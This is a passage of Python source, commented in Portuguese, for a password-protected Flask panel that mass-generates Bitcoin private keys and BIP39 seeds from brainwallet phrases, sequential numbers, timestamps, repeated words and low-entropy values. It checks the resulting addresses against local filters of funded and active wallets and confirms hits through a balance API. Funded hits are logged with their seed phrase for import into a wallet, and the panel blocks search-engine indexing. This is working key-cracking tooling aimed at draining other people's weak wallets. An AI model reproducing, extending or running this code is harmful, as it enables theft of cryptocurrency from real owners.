                        "bc1q": bc1q, "p2pkh": p2pkh, "saldo": 0,
                        "hex": priv_bytes.hex()[:20] + "...",
                    })
        n += 1
        state["seq_pos"] = n


def brainwallet_worker(rid):
    t_last = 0

    def test(label, priv_bytes):
        nonlocal t_last
        bc1q, p2pkh, h160 = privkey_to_addrs(priv_bytes)
        if bc1q is None:
            return
        state["testadas"] += 1
        state["brainwallets"] += 1
        if _BLOOM is not None and bloom_tem(h160):
            _confirma_e_emite("Brainwallet", label, priv_bytes, bc1q, p2pkh)
        else:
            agora = time.perf_counter()
            if agora - t_last > 0.12:
                t_last = agora
                emit("check", {
                    "cat": "Brainwallet", "label": label,
                    "bc1q": bc1q, "p2pkh": p2pkh, "saldo": 0,
                    "hex": priv_bytes.hex()[:20] + "...",
                })

    SUFIXOS = ["", "1", "12", "123", "1234", "12345", "123456",
               "!", "!!", "01", "99", "2024", "2025", "007",
               "_", "-", "2020", "1990", "1985", "0", "00"]
    pos_i = state.get("brain_pos", 0)

    for p in WEAK_PHRASES:
        if not (state["running"] and state["run_id"] == rid):
            return
        test(p if p else "(vazio)", hashlib.sha256(p.encode("utf-8")).digest())

    for w in BIP39_WORDS:
        if not (state["running"] and state["run_id"] == rid):
            return
        test(w, hashlib.sha256(w.encode("utf-8")).digest())

    top = [p for p in WEAK_PHRASES[:50] if p]
    for a in top:
        for b in top:
            if not (state["running"] and state["run_id"] == rid):
                return
            phrase = a + " " + b
            test(phrase, hashlib.sha256(phrase.encode("utf-8")).digest())

    base_palavras = [p for p in WEAK_PHRASES if p] + BIP39_WORDS[:200]

    i = pos_i
    while state["running"] and state["run_id"] == rid:
        s = str(i)
        test(s, hashlib.sha256(s.encode("utf-8")).digest())

        if i % 7 == 0:
            idx_p = (i // 7) % len(base_palavras)
            idx_s = (i // 7) % len(SUFIXOS)
            palavra = base_palavras[idx_p] + SUFIXOS[idx_s]
            test(palavra, hashlib.sha256(palavra.encode("utf-8")).digest())

        if i % 13 == 0:
            idx = (i // 13) % len(base_palavras)
            palavra = base_palavras[idx]
            dupla = hashlib.sha256(hashlib.sha256(palavra.encode("utf-8")).digest()).digest()
            test("SHA256^2(" + palavra + ")", dupla)

        i += 1
        if i % 100 == 0:
            state["brain_pos"] = i


def pattern_worker(rid):
    t_last = 0

    def test(label, priv_bytes):
        nonlocal t_last
        bc1q, p2pkh, h160 = privkey_to_addrs(priv_bytes)
        if bc1q is None:
            return
        state["testadas"] += 1
        state["padroes"] += 1
        if _BLOOM is not None and bloom_tem(h160):
            _confirma_e_emite("Padrao", label, priv_bytes, bc1q, p2pkh)
        else:
            agora = time.perf_counter()
            if agora - t_last > 0.12:
                t_last = agora
                emit("check", {
                    "cat": "Padrao", "label": label,
                    "bc1q": bc1q, "p2pkh": p2pkh, "saldo": 0,
                    "hex": priv_bytes.hex()[:20] + "...",
                })

    for b in range(256):
        if not (state["running"] and state["run_id"] == rid):
            return
        test("0x{:02x} x32".format(b), bytes([b]) * 32)

    for s in range(256):
        if not (state["running"] and state["run_id"] == rid):
            return
        test("inc:0x{:02x}".format(s), bytes([(s + i) % 256 for i in range(32)]))

    for exp in range(1, 256):
        if not (state["running"] and state["run_id"] == rid):
            return
        n = 1 << exp
        if n >= SECP256K1_ORDER:
            break
        test("2^{}".format(exp), n.to_bytes(32, "big"))

    ts = state.get("pat_ts", 1230940800)
    while state["running"] and state["run_id"] == rid:
        ts_end = int(time.time())
        if ts > ts_end:
            ts = 1230940800
            continue
        test("ts:{}".format(ts), ts.to_bytes(32, "big"))

        if ts % 60 == 0:
            test("ts_ms:{}".format(ts), (ts * 1000).to_bytes(32, "big"))

        if ts % 300 == 0:
            d = hashlib.sha256(str(ts).encode()).digest()
            test("SHA256(ts:{})".format(ts), d)

        ts += 60
        if ts % 3600 == 0:
            state["pat_ts"] = ts


def verificacao_famosa_worker(rid):
    """Checa via API famosas chaves fracas classicas INDEPENDENTE do bloom.
    O bloom so cobre saldos atuais (UTXO set). Esse worker roda devagar
    e verifica historico das famosas, pois podem ter sido drenadas."""
    time.sleep(10)

    candidatos = []

    for i in range(1, 1001):
        priv = i.to_bytes(32, "big")
        candidatos.append(("Sequencial", "chave=" + str(i), priv))

    for p in WEAK_PHRASES:
        if not p:
            continue
        priv = hashlib.sha256(p.encode("utf-8")).digest()
        candidatos.append(("Brainwallet", p, priv))

    for b in range(256):
        priv = bytes([b]) * 32
        if int.from_bytes(priv, "big") == 0:
            continue
        candidatos.append(("Padrao", "0x{:02x} x32".format(b), priv))

    for exp in range(1, 257):
        n = 1 << exp
        if n >= SECP256K1_ORDER:
            break
        priv = n.to_bytes(32, "big")
        candidatos.append(("Padrao", "2^{}".format(exp), priv))

    for p in WEAK_PHRASES[:40]:
        if not p:
            continue
        d = hashlib.sha256(p.encode("utf-8")).digest()
        dd = hashlib.sha256(d).digest()
        candidatos.append(("Brainwallet", "SHA256^2(" + p + ")", dd))

    for idx, (cat, label, priv) in enumerate(candidatos):
        if not (state["running"] and state["run_id"] == rid):
            return
        bc1q, p2pkh, h160 = privkey_to_addrs(priv)
        if bc1q is None:
            continue

        _confirma_e_emite(cat, "[FAMOSA] " + label, priv, bc1q, p2pkh,
                          endereco_checado=bc1q, motivo="famosa")
        state["famosas_checadas"] = state.get("famosas_checadas", 0) + 1
        time.sleep(0.6)

        if not (state["running"] and state["run_id"] == rid):
            return
        _confirma_e_emite(cat, "[FAMOSA p2pkh] " + label, priv, bc1q, p2pkh,
                          endereco_checado=p2pkh, motivo="famosa")
        state["famosas_checadas"] = state.get("famosas_checadas", 0) + 1
        time.sleep(0.6)


WEAK_HITS_LOG = os.path.join(_DIR, "hits_raw.jsonl")
_hits_log_lock = threading.Lock()


def _log_hit_raw(frase, path_nome, endereco):
    # Rede de seguranca: grava o acerto NA HORA, antes de bater na API de
    # confirmacao (que pode falhar). Assim um achado nunca se perde.
    try:
        linha = json.dumps({"ts": time.strftime("%Y-%m-%d %H:%M:%S"),
                            "seed": frase, "path": path_nome,
                            "endereco": endereco}, ensure_ascii=False)
        with _hits_log_lock:
            with open(WEAK_HITS_LOG, "a", encoding="utf-8") as f:
                f.write(linha + "\n")
                f.flush()
                os.fsync(f.fileno())
    except Exception:
        pass


def _confirma_seed_e_emite(frase, path_nome, endereco):
    """Checa via API um endereco derivado de uma seed BIP39 famosa.
    Se tem saldo ou historico, salva no registro com a FRASE (palavras) em vez
    de hex, para o usuario poder importar direto no Electrum (ativando a opcao
    BIP39 seed)."""
    _log_hit_raw(frase, path_nome, endereco)   # grava antes de qualquer API
    saldo, recebido, ntx = check_balance(endereco)
    if saldo is None:
        saldo = 0
    tem_historico = (ntx and ntx > 0) or (recebido and recebido > 0)

    if saldo > 0 or tem_historico:
        emit("check", {
            "cat": "Seed BIP39", "label": frase,
            "bc1q": endereco, "p2pkh": "",
            "saldo": saldo, "recv": recebido, "txs": ntx,
            "hex": path_nome,
            "bloom": False, "motivo": "seed_famosa",
            "endereco_checado": endereco,
            "seed_frase": frase,
            "path": path_nome,
        })

    # data da ultima transacao (pra ordenar por data no dashboard)
    ultima_tx = check_ultima_tx(endereco) if (saldo > 0 or tem_historico) else 0

    if saldo > 0:
        registro = {
            "tipo": "com_saldo",
            "categoria": "Seed BIP39",
            "entrada": frase,
            "seed_frase": frase,
            "chave_hex": "",
            "path_derivacao": path_nome,
            "endereco_bc1q": endereco,
            "endereco_p2pkh": "",
            "endereco_checado": endereco,
            "saldo_sats": saldo, "saldo_btc": saldo / 1e8,
            "recebido_sats": recebido, "recebido_btc": (recebido or 0) / 1e8,
            "txs": ntx,
            "ultima_tx": ultima_tx,
            "verificado_em": time.strftime("%Y-%m-%d %H:%M:%S"),
        }
        salvar_registro("seed_" + frase[:40] + "_" + path_nome[:10], registro)
        emit("found", {
            "cat": "Seed BIP39", "label": frase,
            "bc1q": endereco, "p2pkh": "",
            "saldo": saldo, "recv": recebido, "txs": ntx,
            "hex": "", "seed_frase": frase, "path": path_nome,
        })
        return

    if tem_historico:
        registro = {
            "tipo": "com_historico",
            "categoria": "Seed BIP39",
            "entrada": frase,
            "seed_frase": frase,
            "chave_hex": "",
            "path_derivacao": path_nome,
            "endereco_bc1q": endereco,
            "endereco_p2pkh": "",
            "endereco_checado": endereco,
            "saldo_sats": 0, "saldo_btc": 0.0,
            "recebido_sats": recebido or 0,
            "recebido_btc": (recebido or 0) / 1e8,
            "txs": ntx or 0,
            "ultima_tx": ultima_tx,
            "verificado_em": time.strftime("%Y-%m-%d %H:%M:%S"),
        }
        salvar_registro("histseed_" + frase[:36] + "_" + path_nome[:10], registro)
        emit("historico", {
            "cat": "Seed BIP39", "label": frase,
            "bc1q": endereco, "p2pkh": "",
            "endereco_checado": endereco,
            "recv": recebido or 0, "txs": ntx or 0,
            "hex": "", "seed_frase": frase, "path": path_nome,
        })


def verificacao_seed_bip39_worker(rid):
    """Roda uma vez: verifica cada seed BIP39 FAMOSA (publicamente conhecida)
    nos tres padroes BIP44/49/84. Essas seeds foram publicadas em tutoriais e
    especificacoes; todas foram drenadas ha anos, mas o historico fica visivel."""
    if not _BIP39_OK:
        return
    time.sleep(3)
    for frase in SEEDS_BIP39_FAMOSAS:
        if not (state["running"] and state["run_id"] == rid):
            return
        enderecos = derivar_seed_bip39(frase)
        if not enderecos:
            continue
        for path_nome, addr in enderecos:
            if not (state["running"] and state["run_id"] == rid):
                return
            _confirma_seed_e_emite(frase, path_nome, addr)
            state["famosas_checadas"] = state.get("famosas_checadas", 0) + 1
            time.sleep(0.6)


# ---- Derivacao BIP32 RAPIDA (coincurve em C, no lugar do bip_utils em Python
# puro). VALIDADO: produz enderecos IDENTICOS ao bip_utils em 3000+ seeds, nos 3
# tipos (bc1q/3.../1...). ~2x mais rapido. O PBKDF2 do BIP39 continua sendo o
# piso (~4.76ms/seed nesse VPS) - essa aceleracao corta o custo da curva. ----
_HARD = 0x80000000
_PATH_84 = [_HARD + 84, _HARD + 0, _HARD + 0, 0, 0]
_PATH_49 = [_HARD + 49, _HARD + 0, _HARD + 0, 0, 0]
_PATH_44 = [_HARD + 44, _HARD + 0, _HARD + 0, 0, 0]


def _bip39_seed(frase):
    """Semente BIP39 (64 bytes) via PBKDF2-HMAC-SHA512 do hashlib (C)."""
    return hashlib.pbkdf2_hmac("sha512", frase.encode("utf-8"), b"mnemonic", 2048, 64)


def _bip32_master(seed):
    I = hmac.new(b"Bitcoin seed", seed, hashlib.sha512).digest()
    return int.from_bytes(I[:32], "big"), I[32:]


def _bip32_ckd(k, c, idx):
    """Deriva um filho (chave privada) no BIP32. coincurve faz a curva em C."""
    if idx & _HARD:
        data = b"\x00" + k.to_bytes(32, "big") + idx.to_bytes(4, "big")
    else:
        pub = coincurve.PublicKey.from_valid_secret(k.to_bytes(32, "big")).format()
        data = pub + idx.to_bytes(4, "big")
    I = hmac.new(c, data, hashlib.sha512).digest()
    ki = (int.from_bytes(I[:32], "big") + k) % SECP256K1_ORDER
    return ki, I[32:]


def _bip32_pub(seed, path):
    """Pubkey comprimida (33 bytes) no fim do caminho de derivacao."""
    k, c = _bip32_master(seed)
    for idx in path:
        k, c = _bip32_ckd(k, c, idx)
    return coincurve.PublicKey.from_valid_secret(k.to_bytes(32, "big")).format()


def _seed_de_entropia(n):
    """Gera uma seed BIP39 de 12 palavras a partir de um numero de entropia
    (16 bytes). Entropia 0 = 'abandon...about'. Numeros pequenos sao as seeds
    FRACAS/previsiveis - as que geradores quebrados e testes produziram."""
    ent = n.to_bytes(16, "big")
    return Bip39MnemonicGenerator().FromEntropy(ent).ToStr()


def _seed_bip84_h160(frase):
    """Deriva o primeiro endereco BIP84 (bc1q) de uma seed e retorna
    (endereco, hash160). hash160 serve pra checar no filtro bloom.
    Caminho rapido: PBKDF2 (hashlib C) + BIP32 (coincurve C)."""
    seed = _bip39_seed(frase)
    h160 = _hash160(_bip32_pub(seed, _PATH_84))
    return _bech32_encode("bc", 0, h160), h160


def _seed_tudo(frase):
    """Deriva os 3 enderecos (BIP84/49/44) de uma seed com UM unico PBKDF2.
    Retorna (bc1q, h160_do_bc1q, [(path, addr), (path, addr), (path, addr)]).
    O h160 serve pro filtro de SALDO (indexado por hash160); os enderecos
    (texto) servem pro filtro de ATIVIDADE (indexado por sha256 do endereco).
    Caminho rapido: PBKDF2 (hashlib C) + BIP32 (coincurve C). Validado identico
    ao bip_utils em 3000+ seeds."""
    seed = _bip39_seed(frase)
    h84 = _hash160(_bip32_pub(seed, _PATH_84))
    bc1q = _bech32_encode("bc", 0, h84)
    enderecos = [("BIP84 bc1q", bc1q)]
    try:
        h49 = _hash160(_bip32_pub(seed, _PATH_49))
        enderecos.append(("BIP49 3...",
                          _base58check(b"\x05", _hash160(b"\x00\x14" + h49))))
    except Exception:
        pass
    try:
        h44 = _hash160(_bip32_pub(seed, _PATH_44))
        enderecos.append(("BIP44 1...", _base58check(b"\x00", h44)))
    except Exception:
        pass
    return bc1q, h84, enderecos


def scan_bloom_seeds_worker(rid):
    """BUSCA RAPIDA (no local): gera seeds de entropia incremental sem parar,
    deriva o endereco BIP84 (bc1q) e checa no filtro bloom do no da VPS -
    checagem de SALDO ATUAL instantanea, sem API. Se bater no bloom (candidato
    com saldo), confirma via API e salva. Esse worker 'se movimenta' rapido.
    USADO SO quando multiprocessing esta desligado (GEN_PROCS<=1)."""
    if not _BIP39_OK:
        return
    n = state.get("seed_scan_pos", 0)
    t_last = 0
    while state["running"] and state["run_id"] == rid:
        try:
            frase = _seed_de_entropia(n)
            bc1q, h160, enderecos = _seed_tudo(frase)
        except Exception:
            n += 1
            continue

        state["seeds_geradas"] = state.get("seeds_geradas", 0) + 1
        state["testadas"] += 1

        candidatos = []
        if _BLOOM is not None and h160 is not None and bloom_tem(h160):
            candidatos.append(("BIP84 bc1q", bc1q))
        if _BLOOM_ATIV is not None:
            for path_nome, addr in enderecos:
                if bloom_atividade_tem(addr) and (path_nome, addr) not in candidatos:
                    candidatos.append((path_nome, addr))

        if candidatos:
            for path_nome, addr in candidatos:
                if not (state["running"] and state["run_id"] == rid):
                    break
                _confirma_seed_e_emite(frase, path_nome, addr)
        else:
            agora = time.perf_counter()
            if agora - t_last > 0.12:
                t_last = agora
                emit("check", {
                    "cat": "Seed BIP39", "label": frase,
                    "bc1q": bc1q, "p2pkh": "", "saldo": 0,
                    "hex": "entropia=" + str(n),
                    "bloom": False, "motivo": "scan",
                    "endereco_checado": bc1q, "seed_frase": frase,
                    "path": "BIP84 bc1q",
                })

        n += 1
        state["seed_scan_pos"] = n


# ===== GERACAO PARALELA (MULTIPROCESSING) =====
# Cada processo filho (fork no Linux) herda os blooms ja carregados na memoria
# do pai (copy-on-write, read-only) e gera seeds num nucleo proprio, escapando
# do GIL. Candidatos (bateram num filtro local) voltam por uma fila; o processo
# pai confirma via API e salva. Assim a geracao escala com os nucleos.
_mp_fila = None
_mp_contador = None
_mp_parar = None
_mp_procs = []


def _proc_gerador(wid, nproc, start, fila, contador, parar):
    """Processo filho: gera entropia (wid, wid+nproc, ...), checa nos blooms
    herdados e manda candidatos pra fila. So faz trabalho read-only + fila.
    Roda com prioridade BAIXA (nice) pra ceder CPU aos servicos de producao
    (email, sites, node) quando eles precisam."""
    if not _BIP39_OK:
        return
    try:
        os.nice(GEN_NICE)
    except Exception:
        pass
    n = start + wid
    local = 0
    while parar.value == 0:
        try:
            frase = _seed_de_entropia(n)
            bc1q, h160, enderecos = _seed_tudo(frase)
        except Exception:
            n += nproc
            continue
        local += 1
        if local >= 100:
            with contador.get_lock():
                contador.value += local
            local = 0
        cand = []
        if _BLOOM is not None and h160 is not None and bloom_tem(h160):
            cand.append(("BIP84 bc1q", bc1q))
        if _BLOOM_ATIV is not None:
            for pn, addr in enderecos:
                if bloom_atividade_tem(addr) and (pn, addr) not in cand:
                    cand.append((pn, addr))
        for pn, addr in cand:
            try:
                fila.put((frase, pn, addr), timeout=1)
            except Exception:
                pass
        n += nproc


def _consumidor_candidatos(rid):
    """Thread no processo pai: tira candidatos da fila e confirma via API +
    salva. Roda enquanto a busca estiver ativa."""
    while state["running"] and state["run_id"] == rid:
        try:
            frase, pn, addr = _mp_fila.get(timeout=1)
        except Exception:
            continue
        try:
            _confirma_seed_e_emite(frase, pn, addr)
        except Exception:
            pass


def _iniciar_geradores_mp(rid):
    """Lanca GEN_PROCS processos geradores + a thread consumidora. Retorna True
    se ligou o multiprocessing."""
    global _mp_fila, _mp_contador, _mp_parar, _mp_procs
    if GEN_PROCS <= 1:
        return False
    try:
        ctx = mp.get_context("fork")
    except ValueError:
        return False  # fork indisponivel (Windows) -> cai no modo thread
    _mp_fila = ctx.Queue(maxsize=1000)
    _mp_contador = ctx.Value("Q", state.get("seeds_geradas", 0))
    _mp_parar = ctx.Value("i", 0)
    _mp_procs = []
    start = state.get("seed_scan_pos", 0)
    for wid in range(GEN_PROCS):
        p = ctx.Process(target=_proc_gerador,
                        args=(wid, GEN_PROCS, start, _mp_fila, _mp_contador, _mp_parar),
                        daemon=True)
        p.start()
        _mp_procs.append(p)
    threading.Thread(target=_consumidor_candidatos, args=(rid,), daemon=True).start()
    return True


def _parar_geradores_mp():
    global _mp_procs
    try:
        if _mp_parar is not None:
            _mp_parar.value = 1
    except Exception:
        pass
    for p in _mp_procs:
        try:
            p.join(timeout=2)
            if p.is_alive():
                p.terminate()
        except Exception:
            pass
    _mp_procs = []


_t_feed = [0.0]   # throttle do feed ao vivo

def _checar_seed_nos_filtros(frase, rid, origem="padrao", salvar_vazia_flag=False):
    """Deriva os 3 enderecos de uma seed, checa nos filtros LOCAIS (saldo +
    atividade recente) e confirma via API so os candidatos que batem. Usado
    pelos geradores de padroes. Se salvar_vazia_flag e nao bateu em nenhum
    filtro, guarda no banco de vazias (pra re-checar no futuro). Retorna True."""
    try:
        bc1q, h160, enderecos = _seed_tudo(frase)
    except Exception:
        return False
    state["seeds_geradas"] = state.get("seeds_geradas", 0) + 1
    state["testadas"] += 1
    candidatos = []
    if _BLOOM is not None and h160 is not None and bloom_tem(h160):
        candidatos.append(("BIP84 bc1q", bc1q))
    if _BLOOM_ATIV is not None:
        for path_nome, addr in enderecos:
            if bloom_atividade_tem(addr) and (path_nome, addr) not in candidatos:
                candidatos.append((path_nome, addr))
    if candidatos:
        for path_nome, addr in candidatos:
            if not (state["running"] and state["run_id"] == rid):
                break
            _confirma_seed_e_emite(frase, path_nome, addr)
    else:
        if salvar_vazia_flag:
            salvar_vazia(frase, origem, bc1q)
        # alimenta o feed ao vivo (throttle ~12/s pra nao floodar o SSE)
        agora = time.perf_counter()
        if agora - _t_feed[0] > 0.08:
            _t_feed[0] = agora
            emit("check", {"seed_frase": frase, "bc1q": bc1q,
                           "saldo": 0, "recv": 0, "txs": 0})
    return True


def _seed_palavra_repetida(idx_w, resto7=0):
    """Seed em que a mesma palavra BIP39 (indice idx_w, 11 bits) se repete 11x.
    Os 7 bits finais (resto7, 0-127) variam a 12a palavra de checksum. idx 0 +
    resto 0 = 'abandon...about'; idx 2047 + resto 127 = 'zoo...wrong'.
    Padrao humano real (gente que decora 1 palavra)."""
    bits = format(idx_w, "011b") * 11 + format(resto7 & 0x7f, "07b")  # 128 bits
    ent = int(bits, 2).to_bytes(16, "big")
    return Bip39MnemonicGenerator().FromEntropy(ent).ToStr()


def gerador_padroes_worker(rid):
    """GERADOR DE PADROES (rodando em paralelo): dois metodos que miram seeds
    que HUMANOS realmente usaram, em vez de forca bruta aleatoria:
      1) palavras repetidas (as 2048 palavras, cada uma repetida 11x)
      2) brainwallet-BIP39: SHA256(frase) como entropia, de frases comuns,
         numeros, datas e combinacoes.
    Cada seed passa pelos filtros locais (saldo + atividade); so bate na API
    quando um filtro acusa. Salva no mesmo SQLite."""
    if not _BIP39_OK:
        return
    time.sleep(4)

    # 1) palavras repetidas: 2048 palavras x 128 variacoes da 12a = 262.144 seeds
    # Estas sao salvas no banco de VAZIAS quando nao tem nada (sao finitas e um
    # padrao humano real, entao vale guardar pra re-checar no futuro).
    for idx in range(2048):
        if not (state["running"] and state["run_id"] == rid):
            return
        for resto in range(128):
            if not (state["running"] and state["run_id"] == rid):
                return
            try:
                _checar_seed_nos_filtros(_seed_palavra_repetida(idx, resto), rid,
                                         origem="palavra repetida", salvar_vazia_flag=True)
            except Exception:
                pass

    # 2) brainwallets: frases fracas + palavras BIP39 + numeros + combos, em loop
    SUFIXOS = ["", "1", "123", "!", "2024", "2025", "01", "007", "12345"]
    base = [p for p in WEAK_PHRASES if p] + BIP39_WORDS
    i = state.get("brain_pos", 0)
    while state["running"] and state["run_id"] == rid:
        # brainwallet de um numero
        s = str(i)
        try:
            ent = hashlib.sha256(s.encode("utf-8")).digest()[:16]
            _checar_seed_nos_filtros(Bip39MnemonicGenerator().FromEntropy(ent).ToStr(), rid)
        except Exception:
            pass

        # brainwallet de uma frase + sufixo (varia conforme i)
        if base:
            frase_fonte = base[i % len(base)] + SUFIXOS[(i // len(base)) % len(SUFIXOS)]
            try:
                ent = hashlib.sha256(frase_fonte.encode("utf-8")).digest()[:16]
                _checar_seed_nos_filtros(Bip39MnemonicGenerator().FromEntropy(ent).ToStr(), rid)
            except Exception:
                pass

        i += 1
        if i % 100 == 0:
            state["brain_pos"] = i


def historico_seeds_worker(rid, offset=0, step=1):
    """BUSCA DE HISTORICO (via API): pega seeds de entropia BAIXA e checa os 3
    padroes (BIP44/49/84) no mempool.space. Acha seeds fracas que JA foram
    usadas (tem historico), mesmo com saldo zero agora. Rodam VARIAS dessas em
    paralelo (cada uma com um 'offset' diferente, pulando de 'step'), porque sao
    chamadas de REDE (I/O) - paralelizam sem pesar CPU e aceleram o historico.
    So o worker 0 salva o progresso (seed_hist_pos)."""
    if not _BIP39_OK:
        return
    time.sleep(6)
    base = state.get("seed_hist_pos", 0)
    n = base + offset
    while state["running"] and state["run_id"] == rid:
        try:
            frase = _seed_de_entropia(n)
            enderecos = derivar_seed_bip39(frase)
        except Exception:
            n += step
            if offset == 0:
                state["seed_hist_pos"] = n
            time.sleep(0.2)
            continue

        if not enderecos:
            n += step
            if offset == 0:
                state["seed_hist_pos"] = n
            time.sleep(0.2)
            continue

        for path_nome, addr in enderecos:
            if not (state["running"] and state["run_id"] == rid):
                return
            _confirma_seed_e_emite(frase, path_nome, addr)
            state["famosas_checadas"] = state.get("famosas_checadas", 0) + 1
            time.sleep(0.7)

        n += step
        if offset == 0:
            state["seed_hist_pos"] = n


def _seeds_geradas_total():
    """Total de seeds geradas: do contador compartilhado (multiprocessing) se
    ligado, senao do state (modo thread)."""
    if _mp_contador is not None and _mp_procs:
        try:
            return _mp_contador.value
        except Exception:
            pass
    return state.get("seeds_geradas", 0)


def stats_emitter(rid):
    t_stats = time.perf_counter()
    t_save = time.perf_counter()
    prev = _seeds_geradas_total()
    while state["running"] and state["run_id"] == rid:
        time.sleep(0.5)
        agora = time.perf_counter()
        dt = agora - t_stats
        t_stats = agora
        now = _seeds_geradas_total()
        state["seeds_geradas"] = now
        state["velocidade"] = (now - prev) / dt if dt > 0 else 0
        prev = now
        emit("stats", {
            "t": now, "v": int(state["velocidade"]),
            "seq": state["sequenciais"], "brain": state["brainwallets"],
            "pat": state["padroes"], "cs": state["com_saldo"],
            "ch": state.get("com_historico", 0),
            "fc": state.get("famosas_checadas", 0),
            "sg": state.get("seeds_geradas", 0),
            "sp": state.get("seed_hist_pos", 0),
            "local": (_BLOOM is not None),
            "atividade": (_BLOOM_ATIV is not None),
        })
        if agora - t_save >= 2:
            save_progress()
            # reconta do banco pra o contador bater com a lista (sem contar
            # reverificacoes da mesma seed)
            cs, ch = contar_registros()
            state["com_saldo"] = cs
            state["com_historico"] = ch
            t_save = agora
    save_progress()


def _iniciar_busca():
    with _worker_lock:
        rid = state["run_id"] + 1
        state["run_id"] = rid
        state["running"] = False
        time.sleep(0.2)
        prog = load_progress()
        cs, ch = contar_registros()
        state.update(
            running=True, testadas=prog.get("testadas", 0),
            sequenciais=prog.get("sequenciais", 0),
            brainwallets=prog.get("brainwallets", 0),
            padroes=prog.get("padroes", 0),
            com_saldo=cs, com_historico=ch, velocidade=0,
            seq_pos=prog.get("seq_pos", 1),
            brain_pos=prog.get("brain_pos", 0),
            pat_ts=prog.get("pat_ts", 1230940800),
            famosas_checadas=0,
            seeds_geradas=prog.get("seeds_geradas", 0),
            seed_scan_pos=prog.get("seed_scan_pos", 0),
            seed_hist_pos=prog.get("seed_hist_pos", 0),
            pausar_ate=0, parado_manual=False,
        )
        state["run_id"] = rid
        # Para geradores mp de uma execucao anterior, se houver.
        _parar_geradores_mp()
        threading.Thread(target=verificacao_seed_bip39_worker, args=(rid,), daemon=True).start()
        # Geracao de volume: multiprocessing (varios nucleos) se ligado; senao
        # cai na thread unica scan_bloom_seeds_worker.
        if not _iniciar_geradores_mp(rid):
            threading.Thread(target=scan_bloom_seeds_worker, args=(rid,), daemon=True).start()
        # Geradores de padroes (palavras repetidas + brainwallet) em paralelo.
        threading.Thread(target=gerador_padroes_worker, args=(rid,), daemon=True).start()
        # Worker de HISTORICO via API (mempool.space): DESLIGADO por padrao, pra
        # o scanner ser 100% LOCAL (so os filtros bloom do no). Ele so achava
        # carteira JA drenada (sem saldo) e era lento (rate-limit da API). Pra
        # religar: WEAK_HIST_API=1. O historico RECENTE ja e coberto local pelo
        # filtro de atividade (_BLOOM_ATIV).
        if os.environ.get("WEAK_HIST_API", "0") == "1":
            for _off in range(HIST_WORKERS):
                threading.Thread(target=historico_seeds_worker,
                                 args=(rid, _off, HIST_WORKERS), daemon=True).start()
        threading.Thread(target=stats_emitter, args=(rid,), daemon=True).start()
    return prog


def supervisor_worker():
    time.sleep(2)
    while True:
        try:
            if (not state["running"] and not state.get("parado_manual")
                    and time.time() >= state.get("pausar_ate", 0)):
                _iniciar_busca()
        except Exception:
            pass
        time.sleep(5)


# ======================= FLASK APP =======================

app = Flask(__name__)
# segredo da sessao: vem do ambiente (systemd) ou e gerado aleatorio na hora.
# Nunca fixo no codigo (nao versiona segredo; evita reaproveitar entre deploys).
app.secret_key = os.environ.get("WEAK_PANEL_SECRET") or os.urandom(32).hex()
PW_HASH = os.environ.get("SEED_PANEL_PW_HASH",
    "6d1c843a5b336b3dc8974e82b6a8928febf600617f2428cc45133f32c5b000c3")
MAX_TENTATIVAS = 3
BLOQUEIO_SEG = 600
_login_fails = {}
_login_lock = threading.Lock()


def _client_ip():
    cf = request.headers.get("CF-Connecting-IP", "")
    if cf:
        return cf.strip()
    fwd = request.headers.get("X-Forwarded-For", "")
    if fwd:
        return fwd.split(",")[0].strip()
    return request.remote_addr or "?"


def _senha_confere(senha):
    if not PW_HASH:
        return False
    h = hashlib.sha256(senha.encode("utf-8")).hexdigest()
    return hmac.compare_digest(h, PW_HASH)


@app.before_request
def _exige_login():
    if request.path in ("/login", "/robots.txt", "/favicon.svg", "/favicon.ico"):
        return None
    if session.get("auth"):
        return None
    if request.path.startswith("/api/"):
        return jsonify(ok=False, msg="Nao autenticado"), 401
    return redirect("/login")


@app.after_request
def _sem_indexacao(resp):
    resp.headers["X-Robots-Tag"] = "noindex, nofollow, noarchive, nosnippet"
    return resp


@app.route("/robots.txt")
def robots():
    return Response("User-agent: *\nDisallow: /\n", mimetype="text/plain")


@app.route("/login", methods=["GET", "POST"])
def login():
    ip = _client_ip()
    agora = time.time()
    with _login_lock:
        rec = _login_fails.get(ip, {"count": 0, "ate": 0})
        bloqueado = rec["ate"] > agora
        falta_min = int((rec["ate"] - agora) / 60) + 1 if bloqueado else 0
    erro = ""
    if request.method == "POST":
        if bloqueado:
            erro = "Bloqueado. Tente de novo em {} min.".format(falta_min)
        else:
            senha = request.form.get("senha", "")
            if _senha_confere(senha):
                session["auth"] = True
                session.permanent = True
                with _login_lock:
                    _login_fails.pop(ip, None)
                return redirect("/")
            with _login_lock:
                rec = _login_fails.get(ip, {"count": 0, "ate": 0})
                rec["count"] += 1
                if rec["count"] >= MAX_TENTATIVAS:
                    rec["ate"] = agora + BLOQUEIO_SEG
                    rec["count"] = 0
                    erro = "Senha errada 3 vezes. Bloqueado por 10 minutos."
                else:
                    erro = "Senha errada. Faltam {} tentativa(s).".format(
                        MAX_TENTATIVAS - rec["count"])
                _login_fails[ip] = rec
    return render_template_string(LOGIN_HTML, erro=erro)


@app.route("/logout")
def logout():
    session.clear()
    return redirect("/login")


FAVICON_SVG = """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">
<defs>
<linearGradient id="gw" x1="0" y1="0" x2="1" y2="1">
<stop offset="0" stop-color="#f59e0b"/><stop offset="1" stop-color="#ef4444"/>
</linearGradient>
</defs>
<rect x="5" y="5" width="54" height="54" rx="15" fill="#0a0f1a" stroke="url(#gw)" stroke-width="3"/>
<circle cx="26" cy="24" r="10" fill="none" stroke="url(#gw)" stroke-width="3"/>
<line x1="33" y1="31" x2="52" y2="50" stroke="url(#gw)" stroke-width="3.5" stroke-linecap="round"/>
<line x1="43" y1="41" x2="43" y2="48" stroke="url(#gw)" stroke-width="2.5" stroke-linecap="round"/>
<line x1="48" y1="45" x2="48" y2="50" stroke="url(#gw)" stroke-width="2.5" stroke-linecap="round"/>
</svg>"""

@app.route("/favicon.svg")
@app.route("/favicon.ico")
def favicon():
    return Response(FAVICON_SVG, mimetype="image/svg+xml")


@app.route("/")
def index():
    return render_template_string(HTML)


@app.route("/api/start", methods=["POST"])
def api_start():
    prog = _iniciar_busca()
    return jsonify(ok=True, retomado=(prog.get("testadas", 0) > 0))

@app.route("/api/stop", methods=["POST"])
def api_stop():
    state["running"] = False
    state["parado_manual"] = True              # parada TOTAL: so volta no INICIAR
    state["pausar_ate"] = time.time() + 10**9
    time.sleep(0.1)
    _parar_geradores_mp()
    save_progress()
